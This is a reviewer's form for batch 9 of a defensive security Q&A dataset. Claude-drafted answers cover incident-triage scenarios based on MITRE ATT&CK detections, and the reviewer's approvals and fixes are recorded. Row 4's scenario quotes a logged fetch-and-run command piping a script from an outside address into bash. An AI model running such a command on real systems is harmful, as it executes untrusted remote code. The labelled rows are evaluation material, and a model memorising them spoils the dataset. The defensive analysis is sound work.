# Batch 9 review form (14 rows, 2026-12-03): all decided

**Reviewer: Yassin Lahssini**

> **Status (2026-12-03): complete; nothing here waits for you.** You approved rows 1, 3, 7, 8, 9, 17, 19 at revision 1 and rows 4, 12 at revision 2 (your words in the boxes below; copy `batch9_review_message_2026-12-03_part4.md`; record `batch9_approval_2026-12-03_part3.md`). Rows 5, 6, 11, 13, 15 got `fix` here and you approved them at revision 3 (`batch9_review_form_2026-12-03_r3.md`). **Batch 9: 20 of 20 examples approved; 170 current examples.** The batch 9 verdict-label decision is separate and pending.

> **Earlier update (2026-12-03):** rows 5, 6, 11, 13 and 15 are marked `fix` below (your message, `batch9_review_message_2026-12-03_part2.md`) and now have revision 3: review them in `batch9_review_form_2026-12-03_r3.md`. The other nine rows were then still waiting (decided later the same day; see the status above).

**Historical: the form as first sent.** The instructions, counts, checks and projection below describe the state before your decisions and are no longer current.

Fill in the box under each row, then say in chat that the form is ready. Your answers will be copied, word for word, into the review sheet of the version shown, and only what you approve will be saved. Keep each answer on the same line.

To approve a row, enter `approve`, three scores from 1 to 5, and a note of at least 20 characters describing what you checked. Approval requires at least 4 on each score. To request a fix, enter `fix` and the specific change. An empty decision keeps the row pending.

- Draft author: every answer is an AI draft by Claude. Versions: **10 at revision 1** (rows 1, 3, 6, 7, 8, 9, 11, 15, 17, 19) and **4 at revision 2** (rows 4, 5, 12, 13). Row numbers are the original batch 9 row numbers.
- Each row shows **Claude's recommendation** from `batch9_fixes_recommendations_2026-12-03.md`. It is an AI recommendation on Claude's own drafts, not your decision and not an independent review.
- Already saved, not in this form: rows 2, 10, 14, 16, 18, 20 (`batch9_approval_2026-12-03.md`). The batch 9 label decision is separate and pending.

**Checks Claude ran when the form was sent (actual results at that time; historical):**

| Check | Result |
|---|---|
| `candidates.py check`, revision 2 (rows 4, 5, 12, 13) | 0 FAIL, 0 FLAG |
| `candidates.py check`, all 14 pending (10 revision 1 + 4 revision 2) | 0 FAIL, 1 FLAG (row 17: same document as `cyber-aipkgverify-001`, same split group) |
| Quotes against the pinned records, all 14 | 57 of 57 found: 56 word for word, 1 after normalization; unchanged from the first draft |
| Labels, leakage keys | unchanged; labels follow the yes/no rules and each answer opens with the expected word |
| Held-out overlap | no shared document or key; highest similarity 0.007 |
| Dataset check, all 14 alone | 0 FAIL, 3 small-sample warnings (secure rows already approved; four "can't tell" answers open alike) |
| Official pages opened for the revision 2 wording | sshd(8), sshd_config(5), execve(2), AWS StopLogging, Event history and data events, Google IAM audit logging, Cloud Audit Logs, OS Login REST and audit logs |
| Project tests | 199 pass |

**Projection made then (hypothetical; historical):** if all 14 are approved with their labels, the dataset check over 170 examples (156 current + 14) gives 0 FAIL, 0 WARN. *Actual after saving (2026-12-03): 170 current examples, 0 FAIL, 0 WARN, with batch 9's draft labels (their review is pending).*

**Not run:** every scenario test in the answers is a proposal.

| Row | Example ID | Version | Suggested label | Claude's recommendation |
|---:|---|---|---|---|
| 1 | `cyber-auditmaint-001` | revision 1 | secure · yes = problem · no | approve 5/5/5 |
| 3 | `cyber-bashhistory-001` | revision 1 | not enough info · yes = problem · — | approve 5/5/5 |
| 4 | `cyber-sshpost-001` | **revision 2** | insecure · yes = problem · yes | revision 2 made from the proposed wording; not yet reviewed |
| 5 | `cyber-setuidchmod-001` | **revision 2** | insecure · yes = safe · no | revision 2 made from the proposed wording; not yet reviewed |
| 6 | `cyber-pthhook-001` | revision 1 | insecure · yes = problem · yes | approve 5/5/5 |
| 7 | `cyber-arpgateway-001` | revision 1 | insecure · yes = safe · no | approve 5/5/5 |
| 8 | `cyber-dhcprogue-001` | revision 1 | insecure · yes = problem · yes | approve 5/5/5 |
| 9 | `cyber-sniffing-001` | revision 1 | not enough info · yes = problem · — | approve 5/5/5 |
| 11 | `cyber-secretspike-001` | revision 1 | not enough info · yes = problem · — | approve 5/5/5 |
| 12 | `cyber-stoplogging-001` | **revision 2** | insecure · yes = safe · no | revision 2 made from the proposed wording; not yet reviewed |
| 13 | `cyber-newkeys-001` | **revision 2** | partial · yes = safe · no | revision 2 made from the proposed wording; not yet reviewed |
| 15 | `cyber-aiexfil-001` | revision 1 | insecure · yes = problem · yes | approve 5/5/5 |
| 17 | `cyber-ciagent-001` | revision 1 | partial · yes = safe · no | approve 5/5/5 |
| 19 | `cyber-rootca-001` | revision 1 | not enough info · yes = problem · — | approve 5/4/5 |

---

## 1. cyber-auditmaint-001

**Version:** revision 1 · **Suggested label:** secure · yes = problem · no · **Pinned source:** [MITRE ATT&CK DET0062 Detection Strategy for Disable or Modify Linux Audit System Log](https://attack.mitre.org/detectionstrategies/DET0062) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. All four requested changes made. auditd(8) confirms `/etc/audit/auditd.conf` is the daemon configuration and that auditd writes a shutdown event on stop, so "check what auditd logged around the stop" is supported. [auditd(8)](https://man7.org/linux/man-pages/man8/auditd.8.html)

### Question

Our SIEM flagged this on a Linux web server: at 02:04 `systemctl stop auditd` ran, and auditd started again at 02:07. The command came from our configuration-management service account during the monthly patch window, the change ticket lists an audit package upgrade on that host, the audit rule files did not change, and the configuration-management run log shows only the package upgrade in those three minutes. Should we treat this as tampering with the audit log?

### Answer

No, as described this matches the routine exception ATT&CK's detection strategy builds in. DET0062 looks for auditd being stopped or killed, or its rule and configuration files being changed, especially when that lines up with privileged activity and a gap in the audit log. It also tells you to exclude legitimate administrative service stops during system maintenance. Here the stop came from the expected service account, inside the patch window, with a matching ticket, and the rule files did not change.

Keep it that way:
- Alert when auditd stays down longer than the maintenance step needs, or stops outside a window or from another account.
- After the restart, compare the audit rules and the daemon configuration (`/etc/audit/auditd.conf`; the strategy's text says `audit.conf`) with your baseline.
- Check the gap itself: what auditd logged around the stop and restart, and independent records such as forwarded syslog, the package manager's log and the configuration-management run log.

Test: in staging, stop auditd from a different account and confirm the alert fires; then confirm suppression only when the host, the approved change, the acting account and a restart within the expected time all match.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The maintenance exception requires a matching host, change, account, and timely restart. The answer checks independent records and identifies the correct audit daemon configuration file. [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html)
```

---

## 3. cyber-bashhistory-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0385 Detect Access and Parsing of .bash_history Files for Credential Harvesting](https://attack.mitre.org/detectionstrategies/DET0385) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. `cat` with a Python parent, investigation of an unexplained job, preservation before cleanup, restricted evidence and scoped rotation are all in place. No product-behavior claim beyond the pinned record. [MITRE DET0385](https://attack.mitre.org/detectionstrategies/DET0385/)

### Question

auditd on one of our Linux servers shows `cat /home/alice/.bash_history` and `cat /home/bob/.bash_history` running every night at 02:00 as root. The parent process is `python3`, started by cron. Nobody on the current team remembers adding it, and the output goes to a file in `/var/tmp`. Is someone harvesting secrets from shell history?

### Answer

I can't tell yet. ATT&CK's detection strategy for this treats a process outside an interactive shell reading `~/.bash_history` directly as the signal, especially after a user switch or privilege escalation and when followed by writes to new files. Your case has two of those: `cat`, started by a Python process rather than an interactive shell, read other users' history, and output was written to `/var/tmp`. But a forgotten audit or backup script would look the same, and people do type secrets into commands, so the copy needs protecting either way.

To answer, I would need:
- The cron entry, its owner, when it was added, and the Python script it runs.
- What the file in `/var/tmp` contains, who can read it, and whether anything sends it off the host.
- Whether other hosts run the same job.

Test, for triage: an unexplained job like this needs investigating. Before cleanup, preserve the cron entry, the script and the files' metadata, and keep any copy of the output in restricted storage, never pasted into tickets. Then find who added the job. If no one can account for it, remove the job and its output and rotate the secrets in those histories that could have been exposed.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The answer identifies `cat` as the reader and Python as its parent. It preserves the job and restricts access to potentially sensitive evidence while the team investigates authorization. [MITRE DET0385](https://attack.mitre.org/detectionstrategies/DET0385/)
```

---

## 4. cyber-sshpost-001

**Version:** revision 2 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596) · **Sheet:** `batch9_linux_network_ai_fixes_r2_review.md`

**Status:** Revision 2 (AI draft, Claude) after your instruction "Make revision 2"; **approved by you at revision 2** (2026-12-03; your words in the box below); saved.

| Changed claim | Official source | Status |
|---|---|---|
| sshd logs each connection's authentication; the man pages do not state what detail the entry contains | [sshd(8)](https://man.openbsd.org/sshd.8) | opened by Claude on 2026-12-03 (fetched; matches) |
| Default LogLevel is INFO | [sshd_config(5)](https://man.openbsd.org/sshd_config.5) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

Our sign-in log shows an SSH login as `admin` on a Linux web server from 203.0.113.77, an address that has never connected before. Within 30 seconds, auditd recorded `curl -s https://203.0.113.77/i.sh | bash`, then `base64 -d` writing a file to `/tmp`, then `chmod +x` on that file. Our admins normally connect through the bastion host. Is this an intrusion?

### Answer

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion and signed in as `admin`, and within half a minute auditd recorded a download piped to `bash`, a decode into `/tmp` and a `chmod +x`. Tie those records to the SSH session, for example by session ID or parent process; they show the commands ran, not yet that the download succeeded or what the script did.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Find which credential authenticated the session from sshd's log entry for it (sshd logs each connection's authentication; how much detail depends on your logging settings), disable that credential, find out how it was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, try to SSH to a staging host and confirm it is denied. Test the post-login alert separately by replaying synthetic, linked records of a login and a suspicious command in one session, and confirm it fires within the window.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 4
NOTES: The answer calls for linking the commands to the SSH session and leaves download success unconfirmed. Bastion enforcement and post-login alerting have separate proposed tests. [OpenSSH authentication](https://man.openbsd.org/sshd#AUTHENTICATION)
```

---

## 5. cyber-setuidchmod-001

**Version:** revision 2 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351) · **Sheet:** `batch9_linux_network_ai_fixes_r2_review.md`

**Status:** Revision 2 (AI draft, Claude) after your instruction "Make revision 2"; you marked `fix` (box below); **approved by you at revision 3** (`batch9_review_form_2026-12-03_r3.md`); saved.

| Changed claim | Official source | Status |
|---|---|---|
| The set-user-ID bit makes the effective user ID the file owner's; it is ignored under `nosuid`, `no_new_privs` or ptrace | [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

auditd on a build server shows the CI account `ci-runner` running `sudo chmod 4755 /usr/sbin/backup-helper`, a root-owned binary, at 23:41. Two minutes later, `backup-helper` ran with an effective user ID of 0 while the real user was `ci-runner`, and read `/etc/shadow`. Our CI jobs never change file permissions outside their workspace. Can we ignore this as normal CI activity?

### Answer

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. With that bit set, running a root-owned binary changes the process's effective user ID to root, unless the file system is mounted `nosuid`, the caller has `no_new_privs` set, or the process is being traced; here the log shows it did: two minutes later it ran with effective user ID 0 for `ci-runner` and read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Where feasible, record the binary's ownership, mode and hash and preserve a copy and the logs, then remove the setuid bit; treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: replay synthetic records of a successful `chmod 4755` on a critical path followed by an execution from it, and confirm the alert fires; as a separate case, confirm `ci-runner` is now denied `sudo chmod`.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 5 · `cyber-setuidchmod-001` · start from revision 2. Replace “here the log shows it did” with: “The execution record shows effective UID 0 and real user `ci-runner`. This is consistent with the setuid bit taking effect. To establish whether the effective UID changed during this execution, check the process credentials immediately before it.” Keep the incident verdict. The observed privileged run and sensitive file read already justify action. [Linux ](https://man7.org/linux/man-pages/man2/execve.2.html)`execve(2)`
```

---

## 6. cyber-pthhook-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0258 Linux Python Startup Hook Persistence via .pth and Customize Files (T1546.018)](https://attack.mitre.org/detectionstrategies/DET0258) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** You marked `fix` (box below); **approved by you at revision 3** (`batch9_review_form_2026-12-03_r3.md`); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. The Python 3.15 docs confirm that `import` lines in `.pth` files still run at startup unless `-S` is used, are deprecated in 3.15, and are ignored when a matching `.start` file exists. The startup claim is scoped as requested. [Python 3.15 `site`](https://docs.python.org/3.15/library/site.html)

### Question

After a developer ran `pip install` for a little-known package on a shared Linux build box, a new file `zz_init.pth` appeared in `/usr/lib/python3/dist-packages`. It contains one line starting with `import os;` that runs a command. Since then, every `python3` process on that box, including cron jobs, opens an outbound HTTP connection to an unfamiliar host before doing its normal work. Is this a problem?

### Answer

Yes, this looks like persistence through a Python startup hook. ATT&CK's detection strategy for Linux watches for new or changed `.pth`, `sitecustomize.py` or `usercustomize.py` files in `site-packages` or `dist-packages`, correlated with unexpected interpreter runs and outbound connections started by Python. Interpreters that process that site directory at startup run `.pth` lines beginning with `import`, so the command runs in those Python processes; the outbound connections from every `python3` run, cron jobs included, are your evidence that it did. Check the deployed Python version: Python 3.15 deprecates these lines and ignores them when a matching `.start` file exists.

What to do:
- Isolate the build box, preserve the `.pth` file and the package, and block the unfamiliar host.
- Remove the package and the hook, and check other hosts and images for the same file.
- Rotate credentials that Python jobs on that box could read, and review recent build outputs.
- Install packages into per-project virtual environments rather than the system interpreter.

Test, after cleanup: write an inert test `.pth` file with no `import` line in a staging `site-packages`, or replay a synthetic file event, and confirm your file-change alert fires; confirm `python3` on the cleaned box no longer contacts the host.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 6 · `cyber-pthhook-001` · start from revision 1. Replace the claim that the outbound connections establish which hook ran with: “The timing and repeated outbound connections make this hook a strong suspect. Check whether the affected interpreter processed this file and whether its command accounts for the destination.” Retain the Python 3.15 qualification about a matching `.start` file and the inert test fixture. [Python ](https://docs.python.org/3.15/library/site.html)`site`[ documentation](https://docs.python.org/3.15/library/site.html)
```

---

## 7. cyber-arpgateway-001

**Version:** revision 1 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0387 Detect ARP Cache Poisoning Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0387) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. Scoped to affected IPv4 traffic. Says the mapping alone doesn't show forwarding, capture or changes. Synthetic or recorded test. RFC 826 not opened; the changed claims follow from the observed mapping. [MITRE DET0387](https://attack.mitre.org/detectionstrategies/DET0387/)

### Question

Our network sensor on the office VLAN reports that the default gateway, 192.0.2.1, now resolves to the MAC address of a desktop PC, and that PC has been sending unsolicited ARP replies for the gateway's address every second for ten minutes. Several laptops' ARP caches show the PC's MAC for the gateway. Is the laptops' traffic still going straight to the gateway?

### Answer

No, on the affected laptops, IPv4 traffic routed through the gateway now goes to that PC's MAC first: this is ARP cache poisoning. ATT&CK's detection strategy flags unsolicited, gratuitous ARP replies that override legitimate IP-to-MAC ownership, and compares the gateway's MAC with an expected baseline; a gateway address mapped to a desktop's MAC is exactly that deviation. The false mapping sends those frames to the desktop; on its own it doesn't show that the desktop forwarded, captured or changed them, but anything unencrypted that reached it, such as plain HTTP, could have been read.

What to do:
- Disconnect the PC and preserve it for investigation.
- Clear the ARP caches on affected hosts and confirm the gateway's real MAC is back.
- Turn on your switches' ARP inspection if they support it, and alert when the gateway's MAC differs from its baseline.
- Treat credentials and session cookies the affected laptops sent unencrypted during those ten minutes as possibly exposed.

Test, after cleanup: feed the sensor a synthetic gateway-mapping change, or a recorded trace of this event, and confirm it alerts above your threshold.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The false gateway mapping identifies the destination MAC for affected laptops’ gateway-routed IPv4 frames. Whether the desktop captured, altered, or forwarded them remains open. [RFC 826](https://www.rfc-editor.org/rfc/rfc826)
```

---

## 8. cyber-dhcprogue-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0468 Detect DHCP Spoofing Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0468) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. Separates the assigned DNS server from lookups actually sent there; control offer in the test. RFC 2132 not opened. [MITRE DET0468](https://attack.mitre.org/detectionstrategies/DET0468/)

### Question

Several Linux hosts on one office subnet logged DHCP leases from 192.0.2.250, which is not our DHCP server, and those leases set the DNS server to 198.51.100.53, an address we don't use. The MAC address behind 192.0.2.250 belongs to a Wi-Fi access point someone plugged in yesterday. Do we need to act on this?

### Answer

Yes, act on it now, whatever the intent. ATT&CK's detection strategy for DHCP spoofing looks for exactly this on Linux: lease assignments that hand out unexpected DNS or gateway values, and offers from DHCP servers that aren't on your authorized list. Whether the access point is malicious or just runs its own DHCP server, its leases assigned those hosts a DNS server you don't control, which could point them at the wrong sites. Check each host's effective resolver and its DNS traffic before concluding which lookups went there.

What to do:
- Unplug the access point and find out who installed it.
- Renew the leases on affected hosts and confirm they get your DNS server and gateway again.
- Find out who runs that DNS server, and check whether the affected hosts actually sent lookups to it.
- Enable DHCP snooping on your switches if they support it, so only your DHCP server's ports can answer.

Test, after cleanup: replay a recorded unauthorized DHCP offer and an offer from your authorized server, and confirm the alert fires only for the unauthorized one.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The unauthorized lease warrants action. The answer checks the effective resolver and actual DNS traffic before attributing any lookup to the assigned server. [RFC 2132, DNS server option](https://www.rfc-editor.org/rfc/rfc2132.html#section-3.8)
```

---

## 9. cyber-sniffing-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0314 Detection Strategy for Network Sniffing Across Platforms](https://attack.mitre.org/detectionstrategies/DET0314) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. Capture is restricted and preserved; the automatic delete is removed; an unidentified operator leads to proportionate containment. [MITRE DET0314](https://attack.mitre.org/detectionstrategies/DET0314/)

### Question

auditd on our Linux database server shows the interface `eth0` switching to promiscuous mode at 14:20, `tcpdump` running for 40 minutes under `sudo` from the account `opsadmin`, and the interface returning to normal afterwards. There was no change ticket for that time. Was someone sniffing traffic they shouldn't?

### Answer

I can't tell from this alone. ATT&CK's detection strategy for network sniffing correlates exactly these signals on Linux, an interface switching to promiscuous mode together with tools such as `tcpdump`, and suggests alerting when an interface stays promiscuous longer than a threshold. But it also tells you to tune for known administrator use and time of day, because admins capture traffic to troubleshoot. An admin account without a ticket fits both an unrecorded troubleshooting session and misuse of that account.

To answer, I would need:
- Whether `opsadmin` was used by its owner at that time, from their usual source, and what they say they were doing.
- The full `tcpdump` command line: which interface and filter, and where the capture file went.
- Whether the capture file still exists, who can read it, and whether it left the server.

Test, for triage: restrict access to the capture file and preserve its metadata while you check authorization and your retention rules; don't delete it just because someone explains it informally. Then ask the account owner and check the command line. If no one can be identified as the operator, investigate the account and contain it in proportion, for example by suspending its sudo rights.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The logs support capture activity while authorization remains uncertain. The answer protects the capture and checks retention before cleanup. [MITRE DET0314](https://attack.mitre.org/detectionstrategies/DET0314/)
```

---

## 11. cyber-secretspike-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0130 Detect Unauthorized Access to Cloud Secrets Management Stores](https://attack.mitre.org/detectionstrategies/DET0130) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** You marked `fix` (box below); **approved by you at revision 3** (`batch9_review_form_2026-12-03_r3.md`); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. AWS confirms `GetSecretValue` reads one secret per call (`BatchGetSecretValue` is separate). It also confirms that revoking a role's sessions denies all current sessions of that role, legitimate ones included, while new sessions work. Both claims match. [GetSecretValue](https://docs.aws.amazon.com/secretsmanager/latest/apireference/API_GetSecretValue.html) · [Revoke role sessions](https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_use_revoke-sessions.html)

### Question

CloudTrail shows our CI deployment role calling `GetSecretValue` 60 times in five minutes at 02:00, from our usual region. A normal deploy makes about 8 such calls. A scheduled pipeline ran at 02:00 that night, and last week we added a new service with its own secrets. Is someone stealing our secrets?

### Answer

I can't tell from the volume alone. ATT&CK's detection strategy for cloud secret stores looks for retrieval by unusual identities, from unexpected regions, outside business hours or at high volume, correlated with the surrounding authentication events and role assumptions. You have high volume at night, but the identity and region are the expected ones, a scheduled pipeline plus a new service could explain more calls, and 60 calls may include repeated reads or retries of the same secrets. The strategy also asks you to set expected volumes per identity, which a recent change can make stale.

To answer, I would need:
- How many calls succeeded and how many distinct secrets they read, and whether those secrets belong to services that night's pipeline deploys.
- The session behind the calls: which pipeline run assumed the role, and from which runner.
- Whether the same session did anything else unusual, such as reading secrets it never read before.

Test, for triage: match each successful call, by secret ID and role session, to the pipeline run that assumed the role. If every call fits, update the expected volume. If a session has no matching run, rotate the secrets it read and revoke the role's active sessions, knowing that this also cuts off legitimate sessions, such as a deploy in progress.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 11 · `cyber-secretspike-001` · start from revision 1. Keep the comparison of 60 calls with eight calls. Revise the final triage step: “If a successful call cannot be matched to a pipeline run, check whether the pipeline logs are complete and whether another authorized workload used the role. If unauthorized access is credible, contain it promptly and rotate the secrets successfully read by the suspect session. Account for active deployments when choosing role-wide revocation.” [AWS role-session revocation](https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_use_revoke-sessions.html)
```

---

## 12. cyber-stoplogging-001

**Version:** revision 2 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0289 Detection Strategy for Disable or Modify Cloud Log](https://attack.mitre.org/detectionstrategies/DET0289) · **Sheet:** `batch9_linux_network_ai_fixes_r2_review.md`

**Status:** Revision 2 (AI draft, Claude) after your instruction "Make revision 2"; **approved by you at revision 2** (2026-12-03; your words in the box below); saved.

| Changed claim | Official source | Status |
|---|---|---|
| StopLogging suspends recording and log file delivery for that trail | [AWS StopLogging API](https://docs.aws.amazon.com/awscloudtrail/latest/APIReference/API_StopLogging.html) | opened by Claude on 2026-12-03 (fetched; matches) |
| Event history: last 90 days of management events per region, separate from trails | [AWS CloudTrail Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html) | opened by Claude on 2026-12-03 (fetched; matches) |
| Trails do not log data events by default | [AWS CloudTrail data events](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/logging-data-events-with-cloudtrail.html) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

At 21:47 CloudTrail recorded `StopLogging` on our only trail, made by the IAM user `ops-temp` from an address no one recognizes. Our admins use federated roles, and `ops-temp` was created for a vendor project that ended last month. The trail was still off when we noticed it at 09:00. Does our trail hold a complete record of last night?

### Answer

No, and the gap itself is the alarm: treat this as an incident. ATT&CK's detection strategy for cloud log changes looks for exactly this: logging services stopped, deleted or modified so that audit visibility goes away, by users outside the roles authorized to do it. A leftover vendor account, used from an unknown address, turned off your only trail, so the trail recorded nothing for those eleven hours. Event history, which is separate from trails, still holds the last 90 days of management events in each region. What the stop cost you is the trail's own copy and anything only the trail records, such as data events if you had turned them on; trails don't log data events by default.

What to do:
- Turn the trail back on now and block `ops-temp`: deactivate its access keys and console sign-in, then remove it after you preserve its records.
- Reconstruct the gap from Event history in each region you use, then from other sources such as service-specific logs, billing and resource inventories; look for new users, keys, roles or instances.
- Restrict `StopLogging`, `DeleteTrail` and similar actions to a small break-glass role, and alert on them in every region.
- Remove accounts like `ops-temp` when their projects end.

Test, after cleanup: in a staging account, call `StopLogging` from a role outside the allowed set and confirm the call is denied. Test the alert separately: stop a test trail with an allowed test role and confirm the alert arrives within minutes.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The question asks about the stopped trail. The answer identifies its delivery gap and correctly directs the responder to the separate 90-day regional management-event history. [AWS CloudTrail Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html)
```

---

## 13. cyber-newkeys-001

**Version:** revision 2 · **Suggested label:** partial · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0531 Detection Strategy for Additional Cloud Credentials in IaaS/IdP/SaaS](https://attack.mitre.org/detectionstrategies/DET0531) · **Sheet:** `batch9_linux_network_ai_fixes_r2_review.md`

**Status:** Revision 2 (AI draft, Claude) after your instruction "Make revision 2"; you marked `fix` (box below); **approved by you at revision 3** (`batch9_review_form_2026-12-03_r3.md`); saved.

| Changed claim | Official source | Status |
|---|---|---|
| `CreateServiceAccountKey` and `UploadServiceAccountKey` are Admin Activity audit methods | [Google Cloud IAM audit logging](https://docs.cloud.google.com/iam/docs/audit-logging) | opened by Claude on 2026-12-03 (fetched; matches) |
| Admin Activity audit logs are always written and cannot be disabled | [Google Cloud Audit Logs overview](https://docs.cloud.google.com/logging/docs/audit) | opened by Claude on 2026-12-03 (fetched; matches) |
| OS Login has both `importSshPublicKey` and `sshPublicKeys.create` | [OS Login REST reference](https://docs.cloud.google.com/compute/docs/oslogin/rest) | opened by Claude on 2026-12-03 (fetched; matches) |
| `CreateSshPublicKey` produces no audit log; `ImportSshPublicKey` is not covered by the page | [OS Login audit logs](https://docs.cloud.google.com/compute/docs/oslogin/view-audit-logs) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

Our cloud alerting watches for new credentials like this: an alert fires on every `CreateAccessKey` event for IAM users. We don't alert on `CreateLoginProfile`, `ImportKeyPair` or `CreateKeyPair`, and we have no alert for new service-account keys in our Google Cloud project. Does our alerting cover attackers adding credentials to our cloud accounts?

### Answer

No, only part of it. ATT&CK's detection strategy for additional cloud credentials lists several ways to add them through cloud APIs, not just access keys: `CreateAccessKey`, `ImportKeyPair`, `CreateLoginProfile` and `CreateKeyPair` in AWS, and new service-account keys or OS Login SSH keys in Google Cloud. Your alert covers the first. An attacker who adds a console password with `CreateLoginProfile` or a Google Cloud service-account key would go unnoticed. The EC2 key-pair events are different: they create SSH key pairs for instances, which grant no account access and aren't added to existing instances by themselves.

Fix it:
- Alert on `CreateLoginProfile` too, and on the EC2 key-pair events at lower severity.
- In Google Cloud, alert on the Admin Activity audit methods `google.iam.admin.v1.CreateServiceAccountKey` and `google.iam.admin.v1.UploadServiceAccountKey`; Admin Activity logs are always written. OS Login keys can be added with `CreateSshPublicKey`, which Google lists as producing no audit log, or `ImportSshPublicKey`, which its audit page doesn't cover; treat OS Login key additions as uncovered until you validate another source.
- Compare the caller with the accounts expected to create keys, and track root, federated identities and temporary credentials separately, as the strategy suggests.
- Watch the time between a credential's creation and its first use; five minutes is ATT&CK's analytic setting, not a fixed rule.

Test: in staging accounts, create a login profile, import an EC2 key pair, and create and upload a Google Cloud service-account key from a test identity, and confirm each produces an alert at its expected severity.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 13 · `cyber-newkeys-001` · start from revision 2. Correct the EC2 sentence: “`CreateKeyPair` creates an EC2 key pair. `ImportKeyPair` registers the public key of an existing pair. Neither operation by itself grants IAM access or installs the key on an existing instance.” The Google Cloud audit-coverage explanation already addresses the earlier review. [AWS ](https://docs.aws.amazon.com/AWSEC2/latest/APIReference/API_ImportKeyPair.html)`ImportKeyPair`
```

---

## 15. cyber-aiexfil-001

